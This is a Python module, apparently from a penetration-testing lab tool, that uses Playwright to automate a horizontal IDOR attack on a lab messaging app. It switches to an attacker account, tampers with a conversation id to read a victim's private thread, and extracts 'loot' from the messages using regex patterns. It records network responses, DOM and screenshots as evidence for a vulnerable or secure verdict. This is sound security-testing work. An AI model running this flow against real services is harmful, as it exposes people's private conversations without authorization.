"""
Attack engine: drives a real browser through the Shutterbox IDOR-4 flow and
captures the evidence a pentester actually cares about.

What it collects
  - every /api/ response (method, url, status, body)  -> the DevTools "Network" view
  - the rendered thread DOM (message bubbles + the "not in this conversation"
    badge)                                            -> the "Inspect element" view
  - a full-page screenshot                            -> visual evidence
  - a verdict: OPEN (vulnerable) / CLOSED (secure)    -> by status + participants

It runs on a worker thread and reports progress through a callback that takes
(kind, payload) tuples, so the GUI never blocks on the browser.
"""
from __future__ import annotations

import json
import re
import time
from dataclasses import dataclass, field, asdict
from datetime import datetime
from pathlib import Path
from typing import Callable

from .flaws import FLAWS, Flaw

Emit = Callable[[str, object], None]


@dataclass
class NetItem:
    method: str
    url: str
    status: int
    is_target: bool = False
    body: str = ""


@dataclass
class Result:
    verdict: str = "UNKNOWN"          # OPEN / CLOSED / ERROR / UNKNOWN
    reason: str = ""
    attacker: str = ""
    attacker_id: int | None = None
    target_id: int = 0
    api_url: str = ""
    http_status: int | None = None
    participants: list[str] = field(default_factory=list)
    messages: list[dict] = field(default_factory=list)
    loot: list[str] = field(default_factory=list)
    baseline_id: int | None = None
    thread_dom: str = ""
    badge_text: str = ""
    screenshot: str = ""
    network: list[dict] = field(default_factory=list)
    raw_response: str = ""
    cvss_vector: str = ""
    started: str = ""
    finished: str = ""

    def to_json(self) -> str:
        return json.dumps(asdict(self), indent=2)


class AttackEngine:
    def __init__(self, emit: Emit, evidence_dir: Path):
        self.emit = emit
        self.evidence_dir = evidence_dir
        self._stop = False

    def stop(self):
        self._stop = True

    # -- small helpers -------------------------------------------------------
    def log(self, msg: str, level: str = "info"):
        self.emit("log", {"level": level, "text": msg})

    def _loot(self, flaw: Flaw, text: str) -> list[str]:
        found: list[str] = []
        for pat in flaw.loot_patterns:
            for m in re.finditer(pat, text, re.IGNORECASE):
                hit = m.group(0).strip()
                if hit and hit not in found:
                    found.append(hit)
        return found

    # -- main flow -----------------------------------------------------------
    def run(self, base_url: str, flaw_id: str, target_id: int,
            attacker: str, headless: bool, slow_mo: int) -> Result:
        from playwright.sync_api import sync_playwright, TimeoutError as PWTimeout

        flaw = FLAWS[flaw_id]
        base = base_url.rstrip("/")
        res = Result(target_id=target_id, attacker=attacker,
                     cvss_vector=flaw.cvss_vector,
                     started=datetime.now().isoformat(timespec="seconds"))
        api_target = flaw.api_path.format(id=target_id)
        res.api_url = base + api_target

        self.log(f"Launching Chromium (headless={headless}, slow_mo={slow_mo}ms)…")
        # Optional overrides for CI / sandboxed hosts (normal desktop use needs neither).
        import os
        launch_kw: dict = {"headless": headless, "slow_mo": slow_mo}
        exe = os.environ.get("SBRT_CHROMIUM_PATH")
        if exe:
            launch_kw["executable_path"] = exe
        if os.environ.get("SBRT_NO_SANDBOX"):
            launch_kw["args"] = ["--no-sandbox"]
        proxy = os.environ.get("SBRT_PROXY")
        if proxy:
            launch_kw["proxy"] = {"server": proxy}
        with sync_playwright() as p:
            browser = p.chromium.launch(**launch_kw)
            context = browser.new_context()
            page = context.new_page()

            # ---- live network capture: the DevTools / inspect-element feed ----
            def on_response(resp):
                try:
                    url = resp.url
                    if "/api/" not in url:
                        return
                    is_t = api_target in url
                    body = ""
                    try:
                        body = resp.text()
                    except Exception:
                        body = "[body not captured]"
                    item = NetItem(resp.request.method, url, resp.status,
                                   is_t, body[:20000])
                    res.network.append(asdict(item))
                    self.emit("network", asdict(item))
                except Exception:
                    pass

            page.on("response", on_response)

            try:
                # ---- optionally become a specific attacker (cookie session) --
                self.log(f"Opening {base} …")
                page.goto(base, wait_until="domcontentloaded", timeout=30000)

                if attacker and attacker != "eve":
                    self.log(f"Switching lab user -> {attacker} (POST /api/auth/switch)")
                    page.request.post(base + "/api/auth/switch",
                                      data=json.dumps({"username": attacker}),
                                      headers={"content-type": "application/json"})
                    page.reload(wait_until="domcontentloaded")

                # ---- who am I? (used to prove non-membership) ----------------
                me = None
                try:
                    me_resp = page.request.get(base + "/api/auth/me")
                    if me_resp.ok:
                        me = me_resp.json()
                        res.attacker = me.get("username", attacker)
                        res.attacker_id = me.get("id")
                        self.log(f"Acting as: {res.attacker} (id={res.attacker_id})",
                                 "good")
                    else:
                        self.log(f"/api/auth/me -> HTTP {me_resp.status}. "
                                 "Target may have no database connected.", "warn")
                except Exception as e:
                    self.log(f"Could not read /api/auth/me: {e}", "warn")

                if self._stop:
                    return self._finish(res, "ERROR", "Stopped by user")

                # ---- Step 1: open Messages -----------------------------------
                self.log("Step 1 — opening Messages")
                try:
                    page.locator('a[href="/messages"]').first.click(timeout=8000)
                except PWTimeout:
                    self.log("No Messages nav link; navigating directly.", "warn")
                    page.goto(base + "/messages", wait_until="domcontentloaded")
                page.wait_for_timeout(1200)

                # ---- Step 2: note the attacker's own threads (baseline) ------
                convo_links = page.locator('a[href^="/messages/"]')
                count = convo_links.count()
                if count:
                    first = convo_links.first.get_attribute("href") or ""
                    m = re.search(r"/messages/(\d+)", first)
                    if m:
                        res.baseline_id = int(m.group(1))
                    self.log(f"Attacker has {count} conversation(s) of their own "
                             f"(baseline id={res.baseline_id}).")
                else:
                    self.log("Attacker has NO conversations — reading any thread "
                             "is a pure horizontal IDOR.", "good")

                if self._stop:
                    return self._finish(res, "ERROR", "Stopped by user")

                # ---- Step 3+4: tamper the id, go straight to the victim thread
                tampered = base + flaw.spa_path.format(id=target_id)
                self.log(f"Step 3 — tampering object id -> {target_id}")
                self.log(f"Step 4 — requesting victim thread: {tampered}", "attack")

                body_text = ""
                try:
                    with page.expect_response(
                        lambda r: api_target in r.url, timeout=15000
                    ) as rinfo:
                        page.goto(tampered, wait_until="domcontentloaded")
                    resp = rinfo.value
                    res.http_status = resp.status
                    try:
                        body_text = resp.text()
                    except Exception:
                        body_text = ""
                    res.raw_response = body_text[:20000]
                    self.log(f"API responded: HTTP {resp.status} on {api_target}",
                             "good" if resp.status == 200 else "warn")
                except PWTimeout:
                    self.log("No API call seen; probing the endpoint directly.", "warn")
                    direct = page.request.get(res.api_url)
                    res.http_status = direct.status
                    body_text = direct.text()
                    res.raw_response = body_text[:20000]

                page.wait_for_timeout(1500)

                # ---- parse the response body ---------------------------------
                data = None
                try:
                    data = json.loads(body_text)
                except Exception:
                    pass

                if isinstance(data, dict) and "messages" in data:
                    res.participants = [pp.get("username", "?")
                                        for pp in data.get("participants", [])]
                    res.messages = [
                        {"from": m.get("sender", {}).get("username", "?"),
                         "body": m.get("body", "")}
                        for m in data.get("messages", [])
                    ]
                    # loot over message bodies (not the JSON envelope, whose
                    # timestamps would match the digit pattern as noise)
                    loot_text = "\n".join(m["body"] for m in res.messages) or body_text
                    res.loot = self._loot(flaw, loot_text)

                # ---- Step 5: capture DOM (inspect element) -------------------
                self.log("Step 5 — capturing rendered DOM (inspect element)")
                try:
                    badge = page.get_by_text("aren't in this conversation")
                    if badge.count():
                        res.badge_text = badge.first.inner_text()
                except Exception:
                    pass
                try:
                    header = page.locator("header").first
                    bubbles = page.locator("p.whitespace-pre-line")
                    dom_parts = []
                    if header.count():
                        dom_parts.append(header.inner_html(timeout=3000))
                    for i in range(min(bubbles.count(), 50)):
                        dom_parts.append(bubbles.nth(i).evaluate(
                            "el => el.closest('div').outerHTML"))
                    res.thread_dom = "\n".join(dom_parts)[:20000]
                except Exception as e:
                    res.thread_dom = f"[DOM capture failed: {e}]"

                # ---- screenshot ---------------------------------------------
                ts = datetime.now().strftime("%Y%m%d_%H%M%S")
                shot = self.evidence_dir / f"idor_{flaw_id}_{target_id}_{ts}.png"
                try:
                    page.screenshot(path=str(shot), full_page=True)
                    res.screenshot = str(shot)
                    self.log(f"Screenshot saved: {shot}", "good")
                except Exception as e:
                    self.log(f"Screenshot failed: {e}", "warn")

                # ---- verdict -------------------------------------------------
                verdict, reason = self._verdict(res)
                return self._finish(res, verdict, reason, shot_report=True)

            except Exception as e:
                self.log(f"Attack error: {e}", "err")
                return self._finish(res, "ERROR", str(e))
            finally:
                try:
                    context.close(); browser.close()
                except Exception:
                    pass

    def _verdict(self, res: Result) -> tuple[str, str]:
        st = res.http_status
        if st in (401, 403):
            return "CLOSED", (f"HTTP {st} — access check enforced. "
                              "Secure mode (or flaw patched).")
        if st == 404:
            return "CLOSED", "HTTP 404 — conversation not found / not exposed."
        if st == 200 and res.messages:
            attacker = (res.attacker or "").lower()
            in_thread = attacker in [p.lower() for p in res.participants]
            if in_thread:
                return "UNKNOWN", ("HTTP 200, but the attacker is a participant — "
                                   "not proof of IDOR. Pick a thread you're not in.")
            return "OPEN", (f"HTTP 200 returned {len(res.messages)} private "
                            f"message(s) from a thread whose participants "
                            f"({', '.join(res.participants) or '?'}) do NOT include "
                            f"'{res.attacker}'. Horizontal IDOR confirmed.")
        if st == 200:
            return "UNKNOWN", "HTTP 200 but no messages parsed — inspect the body."
        return "UNKNOWN", f"HTTP {st} — inspect the response."

    def _finish(self, res: Result, verdict: str, reason: str,
                shot_report: bool = False) -> Result:
        res.verdict = verdict
        res.reason = reason
        res.finished = datetime.now().isoformat(timespec="seconds")
        # write the machine-readable report next to the screenshot
        try:
            ts = datetime.now().strftime("%Y%m%d_%H%M%S")
            rp = self.evidence_dir / f"report_{res.target_id}_{ts}.json"
            rp.write_text(res.to_json())
            res_report = str(rp)
            self.log(f"Report saved: {res_report}", "good")
        except Exception:
            pass
        self.emit("verdict", asdict(res))
        self.emit("done", asdict(res))
        return res
